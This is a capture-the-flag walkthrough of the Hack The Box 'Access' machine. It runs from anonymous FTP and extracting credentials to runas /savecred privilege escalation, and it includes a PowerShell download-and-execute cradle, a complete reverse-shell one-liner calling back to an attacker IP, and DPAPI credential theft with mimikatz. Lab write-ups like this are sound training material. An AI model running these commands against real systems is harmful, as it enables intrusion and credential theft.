# Access-HTB

````
└─$ cat nmap_report.txt
Starting Nmap 7.99 ( https://nmap.org ) at 2026-08-27 10:47 -0300
Nmap scan report for access.htb (10.129.60.222)
Host is up (0.39s latency).

PORT   STATE SERVICE VERSION
21/tcp open  ftp     Microsoft ftpd
| ftp-anon: Anonymous FTP login allowed (FTP code 230)
|_Can't get directory listing: PASV failed: 425 Cannot open data connection.
| ftp-syst: 
|_  SYST: Windows_NT
23/tcp open  telnet  Microsoft Windows XP telnetd
| telnet-ntlm-info: 
|   Target_Name: ACCESS
|   NetBIOS_Domain_Name: ACCESS
|   NetBIOS_Computer_Name: ACCESS
|   DNS_Domain_Name: ACCESS
|   DNS_Computer_Name: ACCESS
|_  Product_Version: 6.1.7600
80/tcp open  http    Microsoft IIS httpd 7.5
|_http-title: MegaCorp
| http-methods: 
|_  Potentially risky methods: TRACE
|_http-server-header: Microsoft-IIS/7.5
Warning: OSScan results may be unreliable because we could not find at least 1 open and 1 closed port
Device type: general purpose|phone|specialized
Running (JUST GUESSING): Microsoft Windows 2008|7|Vista|2012|Phone (97%)
OS CPE: cpe:/o:microsoft:windows_server_2008:r2 cpe:/o:microsoft:windows_7 cpe:/o:microsoft:windows_vista cpe:/o:microsoft:windows_server_2012:r2 cpe:/o:microsoft:windows_8 cpe:/o:microsoft:windows
Aggressive OS guesses: Microsoft Windows 7 or Windows Server 2008 R2 (97%), Microsoft Windows Vista or Windows 7 (92%), Microsoft Windows Server 2012 R2 (91%), Microsoft Windows Server 2008 R2 or Windows 7 SP1 (91%), Microsoft Windows Server 2008 R2 SP1 or Windows 8 (89%), Microsoft Windows 7 Professional or Windows 8 (89%), Microsoft Windows 7 SP1 or Windows Server 2008 SP2 or 2008 R2 SP1 (89%), Microsoft Windows 8.1 Update 1 (89%), Microsoft Windows Phone 7.5 or 8.0 (89%), Microsoft Windows Vista SP0 or SP1, Windows Server 2008 SP1, or Windows 7 (89%)
No exact OS matches for host (test conditions non-ideal).
Network Distance: 2 hops
Service Info: OSs: Windows, Windows XP; CPE: cpe:/o:microsoft:windows, cpe:/o:microsoft:windows_xp

Host script results:
|_clock-skew: -1s

TRACEROUTE (using port 21/tcp)
HOP RTT       ADDRESS
1   369.85 ms 10.10.16.1
2   552.58 ms access.htb (10.129.60.222)

OS and Service detection performed. Please report any incorrect results at https://nmap.org/submit/ .
Nmap done: 1 IP address (1 host up) scanned in 33.61 seconds
````

Since FTP is open let's scan it. Just login with anonymous:anonymous as credentials: 

<img width="1917" height="245" alt="image" src="https://github.com/user-attachments/assets/e783e6ad-abef-4041-a9e5-9af29dac638f" />

There are two folders being shared here, let's download them with wget:
````
wget -m --no-passive ftp://anonymous:anonymous@<machine-ip>
````

````
└─$ wget -m --no-passive ftp://anonymous:anonymous@access.htb 
--2026-08-27 14:50:04--  ftp://anonymous:*password*@access.htb/
           => ‘access.htb/.listing’
Resolving access.htb (access.htb)... 10.129.60.222
Connecting to access.htb (access.htb)|10.129.60.222|:21... connected.
Logging in as anonymous ... Logged in!
==> SYST ... done.    ==> PWD ... done.
==> TYPE I ... done.  ==> CWD not needed.
==> PORT ... done.    ==> LIST ... done.

access.htb/.listing                                            [ <=>                                                                                                                                     ]      97  --.-KB/s    in 0s      

==> PORT ... done.    ==> LIST ... done.

access.htb/.listing                                            [ <=>                                                                                                                                     ]      97  --.-KB/s    in 0s      

2026-08-27 14:50:07 (17.8 MB/s) - ‘access.htb/.listing’ saved [194]

--2026-08-27 14:50:07--  ftp://anonymous:*password*@access.htb/Backups/
           => ‘access.htb/Backups/.listing’
==> CWD (1) /Backups ... done.
==> PORT ... done.    ==> LIST ... done.

access.htb/Backups/.listing                                    [ <=>                                                                                                                                     ]      51  --.-KB/s    in 0s      

2026-08-27 14:50:08 (7.03 MB/s) - ‘access.htb/Backups/.listing’ saved [51]

--2026-08-27 14:50:08--  ftp://anonymous:*password*@access.htb/Backups/backup.mdb
           => ‘access.htb/Backups/backup.mdb’
==> CWD not required.
==> PORT ... done.    ==> RETR backup.mdb ... done.
Length: 5652480 (5.4M)

access.htb/Backups/backup.mdb                              100%[========================================================================================================================================>]   5.39M   392KB/s    in 32s     

2026-08-27 14:50:42 (172 KB/s) - ‘access.htb/Backups/backup.mdb’ saved [5652480]

--2026-08-27 14:50:42--  ftp://anonymous:*password*@access.htb/Engineer/
           => ‘access.htb/Engineer/.listing’
==> CWD (1) /Engineer ... done.
==> PORT ... done.    ==> LIST ... done.

access.htb/Engineer/.listing                                   [ <=>                                                                                                                                     ]      59  --.-KB/s    in 0s      

2026-08-27 14:50:43 (7.66 MB/s) - ‘access.htb/Engineer/.listing’ saved [59]

--2026-08-27 14:50:43--  ftp://anonymous:*password*@access.htb/Engineer/Access%20Control.zip
           => ‘access.htb/Engineer/Access Control.zip’
==> CWD not required.
==> PORT ... done.    ==> RETR Access Control.zip ... done.
Length: 10870 (11K)

access.htb/Engineer/Access Control.zip                     100%[========================================================================================================================================>]  10.62K  13.3KB/s    in 0.8s    

2026-08-27 14:50:45 (13.3 KB/s) - ‘access.htb/Engineer/Access Control.zip’ saved [10870]

FINISHED --2026-08-27 14:50:45--
Total wall clock time: 41s
Downloaded: 5 files, 5.4M in 33s (168 KB/s)
````
We'll go back to files we downloaded in a minute. First let's check out the supposed telnet that is open at port 23:
````
└─$ telnet access.htb   
Trying 10.129.60.222...
Connected to access.htb.
Escape character is '^]'.
Welcome to Microsoft Telnet Service 

login: anonymous
password: 
The handle is invalid.
````

We'll need credentials to access telnet here. Next, let's look at the website at port 80:

<img width="1478" height="797" alt="image" src="https://github.com/user-attachments/assets/6f1d6dd3-c1b1-4c62-b1af-343cff29df74" />

Robots and index.html show nothing new. Download the image and inspect it with exiftool:
````
wget http://access.htb/out.jpeg
$ exiftool out.jpg                               
ExifTool Version Number         : 13.55
File Name                       : out.jpg
Directory                       : .
File Size                       : 89 kB
File Modification Date/Time     : 2018:08:24 16:39:30-03:00
File Access Date/Time           : 2026:08:27 15:15:26-03:00
File Inode Change Date/Time     : 2026:08:27 15:15:35-03:00
File Permissions                : -rw-rw-r--
File Type                       : JPEG
File Type Extension             : jpg
MIME Type                       : image/jpeg
JFIF Version                    : 1.01
Resolution Unit                 : inches
X Resolution                    : 96
Y Resolution                    : 96
Image Width                     : 640
Image Height                    : 480
Encoding Process                : Baseline DCT, Huffman coding
Bits Per Sample                 : 8
Color Components                : 3
Y Cb Cr Sub Sampling            : YCbCr4:2:0 (2 2)
Image Size                      : 640x480
Megapixels                      : 0.307
````
Nothing seems out of order. Let's check for steganography:
````
strings 10.129.60.222
````

<img width="1060" height="502" alt="image" src="https://github.com/user-attachments/assets/98189572-f9c8-494b-91d8-6e5b50cd5c79" />

Nothning usefull here. Check vhost with ffuf:
````
ffuf -w ~/Documents/seclists/Discovery/DNS/combined_subdomains.txt -u http://access.htb -H "Host: FUZZ.access.htb" -fs 391
````
Leave this executing while we investigate the files we downloaded via ftp. Firts let's try to unzip 'Access Control.zip':
````
└─$ unzip 'Acess Control.zip'
unzip:  cannot find or open Acess Control.zip, Acess Control.zip.zip or Acess Control.zip.ZIP.
````
No luck. if we try it with 7zip, we are prompted for a password, that we don't have:

<img width="1917" height="380" alt="image" src="https://github.com/user-attachments/assets/9d2a24be-bbf3-485c-a95e-21b03c72d221" />


Let's try and find out what type o f cryptography is being used here:
````
7z l -slt Acess\ Control.zip
````

<img width="1917" height="536" alt="image" src="https://github.com/user-attachments/assets/546596c0-a25a-4849-9389-8c49c2dff77c" />

AES-256. We can pass this file as a hash to john so we can try to manually decrypt it:
````
zip2john Access\ Control.zip
````
This returns a hash that we can write to a file, so we can pass it on to john:
````
zip2john Access\ Control.zip > access.txt
````
Let's go back and have a look at the .mdb file. Mdb files are microsoft access database files. Let's see if there are any compreesible strings over here:
<img width="862" height="558" alt="image" src="https://github.com/user-attachments/assets/01a98db5-5722-45ab-ad4e-4d8024e097c7" />

Seems to be a database. Let's clean it up a bit. String -n 8 is going to get rid of anything that is not a character:
````
strings -n 8 backup.mdb
````

We seem to have a password here access4u@security

<img width="1018" height="407" alt="image" src="https://github.com/user-attachments/assets/62c8d48e-57d9-4f33-ace8-0bad3eb5f3ac" />

Let's try it at the .zip file:
````
└─$ 7z x Access\ Control.zip

7-Zip 26.02 (x64) : Copyright (c) 1999-2026 Igor Pavlov : 2026-06-25
 64-bit locale=en_US.UTF-8 Threads:128 OPEN_MAX:4096, ASM

Scanning the drive for archives:
1 file, 10870 bytes (11 KiB)

Extracting archive: Access Control.zip
--
Path = Access Control.zip
Type = zip
Physical Size = 10870

    
Would you like to replace the existing file:
  Path:     ./Access Control.pst
  Size:     0 bytes
  Modified: 2018-08-23 21:13:52
with the file from archive:
  Path:     Access Control.pst
  Size:     271360 bytes (265 KiB)
  Modified: 2018-08-23 21:13:52
? (Y)es / (N)o / (A)lways / (S)kip all / A(u)to rename all / (Q)uit? Y

                         
Enter password (will not be echoed):
Everything is Ok

Size:       271360
Compressed: 10870
````

And it works:

<img width="1912" height="147" alt="image" src="https://github.com/user-attachments/assets/7bd95285-ec0d-4527-9ebd-c6f910b5b27b" />

The .pst file that was giving us trouble has been fully decompressed. Pst files are a common filetype for outlook local data archives. To change it into something readable we can use a tool like readpst:
````
readpst 'Access Control.pst'
````
This'll generate a 'Access Control.mbox', that can be read with cat:

we found the following:

<img width="1915" height="497" alt="image" src="https://github.com/user-attachments/assets/7fa070f8-68ce-43b4-9b91-8af446cb79e9" />

The password for the security account has been changed to 4Cc3ssC0ntr0ller. But where can we login hum.

````
─$ telnet access.htb
Trying 10.129.61.119...
Connected to access.htb.
Escape character is '^]'.
seWelcome to Microsoft Telnet Service 

login: security
password: 

*===============================================================
Microsoft Telnet Server.
*===============================================================
C:\Users\security>ls
'ls' is not recognized as an internal or external command,
operable program or batch file.

C:\Users\security>dir
 Volume in drive C has no label.
 Volume Serial Number is 8164-DB5F

 Directory of C:\Users\security

08/23/2018  11:52 PM    <DIR>          .
08/23/2018  11:52 PM    <DIR>          ..
08/24/2018  08:37 PM    <DIR>          .yawcam
08/21/2018  11:35 PM    <DIR>          Contacts
08/28/2018  07:51 AM    <DIR>          Desktop
08/21/2018  11:35 PM    <DIR>          Documents
08/21/2018  11:35 PM    <DIR>          Downloads
08/21/2018  11:35 PM    <DIR>          Favorites
08/21/2018  11:35 PM    <DIR>          Links
08/21/2018  11:35 PM    <DIR>          Music
08/21/2018  11:35 PM    <DIR>          Pictures
08/21/2018  11:35 PM    <DIR>          Saved Games
08/21/2018  11:35 PM    <DIR>          Searches
08/24/2018  08:39 PM    <DIR>          Videos
               0 File(s)              0 bytes
              14 Dir(s)   3,346,624,512 bytes free

C:\Users\security>cd Desktop

C:\Users\security\Desktopdir
 Volume in drive C has no label.
 Volume Serial Number is 8164-DB5F

 Directory of C:\Users\security\Desktop

08/28/2018  07:51 AM    <DIR>          .
08/28/2018  07:51 AM    <DIR>          ..
08/28/2026  07:03 PM                34 user.txt
               1 File(s)             34 bytes
               2 Dir(s)   3,346,624,512 bytes free

````
security:4Cc3ssC0ntr0ller works over telnet. Now let's keep taking a look at the system.
Something interesting is the ZKTeco software installed. Apparecntly it's associated to a access controll panel hardaware

<img width="1915" height="210" alt="image" src="https://github.com/user-attachments/assets/4e95384e-6a2c-4f16-9d61-024bdfa744f8" />

There is aldo ZKAccess3.5 sofware isntalled over at Public\Desktop

<img width="1912" height="287" alt="image" src="https://github.com/user-attachments/assets/416dc9ab-2c2c-4291-adb7-fadc5cf2d239" />

Basically this is instructing us that there is a command that runs as administrator. Runas functions in a simillar manner as sudo does in linux systems.
One of the main differences is that this would not be a good test:
````
C:\Users\security>runas /user:ACCESS\Administrator /savecred "cmd.exe /c whoami"
````
The reason for this is that runas wont execute that at the shame shell we are using as security, but it would open a nwe administrator shell and execute the command, amd we would not see it run. Now this command is interesting because /savecred tells us that we can run as administrator without having to enter administrator credentials.
Now, we can try to make some tests. First, let's try the whoami, but let's try to execute it and then save it's contents somewhere so htat we can access it. Copy paste the following:
```` 
runas /user:ACCESS\Administrator /savecred "cmd.exe /c whoami > C:\test-whoami.txt"
````
<img width="1917" height="127" alt="image" src="https://github.com/user-attachments/assets/8dd028e6-d673-4fb5-969f-6c6d733ae0c2" />

Good, now this tells us that we can in fact execute as administrator, because the whoami9 returns as adminitrator.
Now we let's try to get a shell. To test if this is possible let's try a test IEX.

First make a www directory to serve from:
````
mkdir www
````
Then open a simple python http server inside www:
````
python -m http.server
````

Then create a test.ps1 file, it's contents should be:
````
Write-Output "Read me and succeed!" > C:\test.txt
````
Then, go back to telnet, and execute the following:
````
runas /user:ACCESS\Administrator /savecred "powershell iex(new-object net.webclient).downloadstring('http://10.10.17.160:8000/test.ps1')"
````
Now go check the python server:
<img width="1917" height="70" alt="image" src="https://github.com/user-attachments/assets/1d46bdd5-7e52-40a0-9ae9-42e92094dbdc" />

Good, our target executed a Get on test.ps1. Now to see if it executed:
````
type C:\test.txt
````
<img width="1917" height="87" alt="image" src="https://github.com/user-attachments/assets/caafcae8-6368-42a0-a469-44192b1c0a64" />

The machine is finished, now we know that we can execute powershell code. We could actually read root.txt this way, but now let's return a shell:
Copy and save this in a shell.ps1 file inside your www directory, just be carefull to trade your-ip and your port for you tun0 ip and your por of choice, like 4444:
````
$client = New-Object System.Net.Sockets.TCPClient('your-ip',your-port);$stream = $client.GetStream();[byte[]]$bytes = 0..65535|%{0};while(($i = $stream.Read($bytes, 0, $bytes.Length)) -ne 0){;$data = (New-Object -TypeName System.Text.ASCIIEncoding).GetString($bytes,0, $i);$sendback = (iex $data 2>&1 | Out-String );$sendback2 = $sendback + 'PS ' + (pwd).Path + '> ';$sendbyte = ([text.encoding]::ASCII).GetBytes($sendback2);$stream.Write($sendbyte,0,$sendbyte.Length);$stream.Flush()};$client.Close()
````
Then open a new shell tab and start netcat, the value of your port must be the same as the one at shell.ps1:
````
nc -lnvp <your-port>
````
Make sure the python server is also running at the same directory that shell.ps1 is stored, then copy paste this into the target machine:
````
runas /user:ACCESS\Administrator /savecred "powershell iex(new-object net.webclient).downloadstring('http://10.10.17.160:8000/shell.ps1')"
```` 

See that the get from target happened:
<img width="1230" height="86" alt="image" src="https://github.com/user-attachments/assets/6e9de5d7-befd-46de-93bf-764c7b32a341" />

And confirm that you got shell at netcat:
<img width="1911" height="200" alt="image" src="https://github.com/user-attachments/assets/136a23b7-9eae-490d-b6bf-62f084b1ca31" />

Then finally, type the root.txt:
<img width="1915" height="356" alt="image" src="https://github.com/user-attachments/assets/8cfbe77d-3a6f-448b-b526-2fda0d897304" />

This was the mas obvious way to get root with this machine, but there are other says as well.

DPAPI Exploration:
The stored passwords are encrypted using the same key, that includes adminstrator credentials. First we must accquired the master key:
Go to this path as security:

````
cd C:\users\security\Appdata\roaming\Microsoft\Protect\S-1-5-21-953262931-566350628-63446256-1001
````

<img width="1305" height="205" alt="image" src="https://github.com/user-attachments/assets/7560caaf-b51d-4d49-9ea9-7a5bbaa2b430" />

Use certutil to encode it:
````
certutil -encode 0792c32e-48a5-4fe3-8b43-d93d64590580 output
````
<img width="1881" height="282" alt="image" src="https://github.com/user-attachments/assets/465846d8-c839-4ed7-bf22-4daa7e33655e" />

I’ll paste that base64 text into a file on my machine, and decode it:

````
cat masterkey.b64 | base64 -d > masterkey
````

I’ll do the same thing for the credentials file:

````
C:\Users\security\AppData\Roaming\Microsoft\Credentials>dir /a
 Volume in drive C has no label.
 Volume Serial Number is 8164-DB5F

 Directory of C:\Users\security\AppData\Roaming\Microsoft\Credentials

08/22/2018  10:18 PM    <DIR>          .
08/22/2018  10:18 PM    <DIR>          ..
08/22/2018  10:18 PM               538 51AB168BE4BDB3A603DADE4F8CA81290
               1 File(s)            538 bytes
               2 Dir(s)   3,349,053,440 bytes free

C:\Users\security\AppData\Roaming\Microsoft\Credentials>certutil -encode 51AB168BE4BDB3A603DADE4F8CA81290 output
Input Length = 538
Output Length = 800
CertUtil: -encode command completed successfully.

C:\Users\security\AppData\Roaming\Microsoft\Credentials>type output
-----BEGIN CERTIFICATE-----
AQAAAA4CAAAAAAAAAQAAANCMnd8BFdERjHoAwE/Cl+sBAAAALsOSB6VI40+LQ9k9
ZFkFgAAAACA6AAAARQBuAHQAZQByAHAAcgBpAHMAZQAgAEMAcgBlAGQAZQBuAHQA
aQBhAGwAIABEAGEAdABhAA0ACgAAABBmAAAAAQAAIAAAAPW7usJAvZDZr308LPt/
MB8fEjrJTQejzAEgOBNfpaa8AAAAAA6AAAAAAgAAIAAAAPlkLTI/rjZqT3KT0C8m
5Ecq3DKwC6xqBhkURY2t/T5SAAEAAOc1Qv9x0IUp+dpf+I7c1b5E0RycAsRf39nu
WlMWKMsPno3CIetbTYOoV6/xNHMTHJJ1JyF/4XfgjWOmPrXOU0FXazMzKAbgYjY+
WHhvt1Uaqi4GdrjjlX9Dzx8Rou0UnEMRBOX5PyA2SRbfJaAWjt4jeIvZ1xGSzbZh
xcVobtJWyGkQV/5v4qKxdlugl57pFAwBAhDuqBrACDD3TDWhlqwfRr1p16hsqC2h
X5u88cQMu+QdWNSokkr96X4qmabp8zopfvJQhAHCKaRRuRHpRpuhfXEojcbDfuJs
ZezIrM1LWzwMLM/K5rCnY4Sg4nxO23oOzs4q/ZiJJSME21dnu8NAAAAAY/zBU7zW
C+/QdKUJjqDlUviAlWLFU5hbqocgqCjmHgW9XRy4IAcRVRoQDtO4U1mLOHW6kLaJ
vEgzQvv2cbicmQ==
-----END CERTIFICATE-----
````
````
cat credentials.b64 | base64 -d > credentials
````
I’ll move to a Windows host, and fire up mimikatz. I’ll use the dpapi::masterkey command to decrypt the master key using the password from the security account:
````
dpapi::masterkey /in:\path\to\masterkey /sid:S-1-5-21-953262931-566350628-63446256-1001 /password:4Cc3ssC0ntr0ller
````
The use the masterkey to decode the administrator credential:
````

**MASTERKEYS**
  dwVersion          : 00000002 - 2
  szGuid             : {0792c32e-48a5-4fe3-8b43-d93d64590580}
  dwFlags            : 00000005 - 5
  dwMasterKeyLen     : 000000b0 - 176
  dwBackupKeyLen     : 00000090 - 144
  dwCredHistLen      : 00000014 - 20
  dwDomainKeyLen     : 00000000 - 0
[masterkey]
  **MASTERKEY**
    dwVersion        : 00000002 - 2
    salt             : 9c51ca4d00708c73d4fbff60b95e549e
    rounds           : 000043f8 - 17400
    algHash          : 0000800e - 32782 (CALG_SHA_512)
    algCrypt         : 00006610 - 26128 (CALG_AES_256)
    pbKey            : e78fb1d989c4ccd7a05285c17fae1c31ad1210f7ada051ae3203536df613e63a0e4647ca9ed51407637d8c1cc2ad16b2306aab56d7d2707b0c77422e7de39eb8bdfcca55044b4a7f853b6f0b3333213b5b0d80c7c1021f6c4ac2f5fa3772adbe50af7fdf07b0e0ea940d70a1245db7df847f615530a93895012a3ad9c7a8c39cc0592d06d714c9ee8fe34ced5062c412

[backupkey]
  **MASTERKEY**
    dwVersion        : 00000002 - 2
    salt             : 4bb6dd9b5b9656d97b78f114796457f4
    rounds           : 000043f8 - 17400
    algHash          : 0000800e - 32782 (CALG_SHA_512)
    algCrypt         : 00006610 - 26128 (CALG_AES_256)
    pbKey            : 0fe6b3aa5dd3af46bd7a87cbc0161fc41ae13f8714a22bcb5bda86f24d95ad03369a5335159185d0276743d0c1132b35fdaffad247d3c4f5f43260413c28b401ed70e42e0184f9e8c4668abc36eb7327bd2c7374a2381b4cdd4ea7c465deaa755e0f53672473900db8868b428327edaa

[credhist]
  **CREDHIST INFO**
    dwVersion        : 00000003 - 3
    guid             : {009668e5-9305-401b-ba0d-dfa0e11b34d0}



[masterkey] with password: 4Cc3ssC0ntr0ller (normal user)
  key : b360fa5dfea278892070f4d086d47ccf5ae30f7206af0927c33b13957d44f0149a128391c4344a9b7b9c9e2e5351bfaf94a1a715627f27ec9fafb17f9b4af7d2
  sha1: bf6d0654ef999c3ad5b09692944da3c0d0b68afe
  ````
Now we can decrypt the credential using the sha1 we got:
````
mimikatz # dpapi::cred /in:\users\diogo\downloads\credentials
**BLOB**
  dwVersion          : 00000001 - 1
  guidProvider       : {df9d8cd0-1501-11d1-8c7a-00c04fc297eb}
  dwMasterKeyVersion : 00000001 - 1
  guidMasterKey      : {0792c32e-48a5-4fe3-8b43-d93d64590580}
  dwFlags            : 20000000 - 536870912 (system ; )
  dwDescriptionLen   : 0000003a - 58
  szDescription      : Enterprise Credential Data

  algCrypt           : 00006610 - 26128 (CALG_AES_256)
  dwAlgCryptLen      : 00000100 - 256
  dwSaltLen          : 00000020 - 32
  pbSalt             : f5bbbac240bd90d9af7d3c2cfb7f301f1f123ac94d07a3cc012038135fa5a6bc
  dwHmacKeyLen       : 00000000 - 0
  pbHmackKey         :
  algHash            : 0000800e - 32782 (CALG_SHA_512)
  dwAlgHashLen       : 00000200 - 512
  dwHmac2KeyLen      : 00000020 - 32
  pbHmack2Key        : f9642d323fae366a4f7293d02f26e4472adc32b00bac6a061914458dadfd3e52
  dwDataLen          : 00000100 - 256
  pbData             : e73542ff71d08529f9da5ff88edcd5be44d11c9c02c45fdfd9ee5a531628cb0f9e8dc221eb5b4d83a857aff13473131c927527217fe177e08d63a63eb5ce5341576b33332806e062363e58786fb7551aaa2e0676b8e3957f43cf1f11a2ed149c431104e5f93f20364916df25a0168ede23788bd9d71192cdb661c5c5686ed256c8691057fe6fe2a2b1765ba0979ee9140c010210eea81ac00830f74c35a196ac1f46bd69d7a86ca82da15f9bbcf1c40cbbe41d58d4a8924afde97e2a99a6e9f33a297ef2508401c229a451b911e9469ba17d71288dc6c37ee26c65ecc8accd4b5b3c0c2ccfcae6b0a76384a0e27c4edb7a0ecece2afd9889252304db5767bbc3
  dwSignLen          : 00000040 - 64
  pbSign             : 63fcc153bcd60befd074a5098ea0e552f8809562c553985baa8720a828e61e05bd5d1cb8200711551a100ed3b853598b3875ba90b689bc483342fbf671b89c99

Decrypting Credential:
 * volatile cache: GUID:{0792c32e-48a5-4fe3-8b43-d93d64590580};KeyHash:bf6d0654ef999c3ad5b09692944da3c0d0b68afe
**CREDENTIAL**
  credFlags      : 00000030 - 48
  credSize       : 000000f4 - 244
  credUnk0       : 00002004 - 8196

  Type           : 00000002 - 2 - domain_password
  Flags          : 00000000 - 0
  LastWritten    : 22/08/2018 21:18:49
  unkFlagsOrSize : 00000038 - 56
  Persist        : 00000003 - 3 - enterprise
  AttributeCount : 00000000 - 0
  unk0           : 00000000 - 0
  unk1           : 00000000 - 0
  TargetName     : Domain:interactive=ACCESS\Administrator
  UnkData        : (null)
  Comment        : (null)
  TargetAlias    : (null)
  UserName       : ACCESS\Administrator
  CredentialBlob : 55Acc3ssS3cur1ty@megacorp
  Attributes     : 0
````
Now you can access telnet with administrator:55Acc3ssS3cur1ty@megacorp

The process we used (codyinf de codind and decoding and decoding) could be done to taht .lnk file, then a tool called https://github.com/HarmJ0y/pylnker can be used to really open it up.



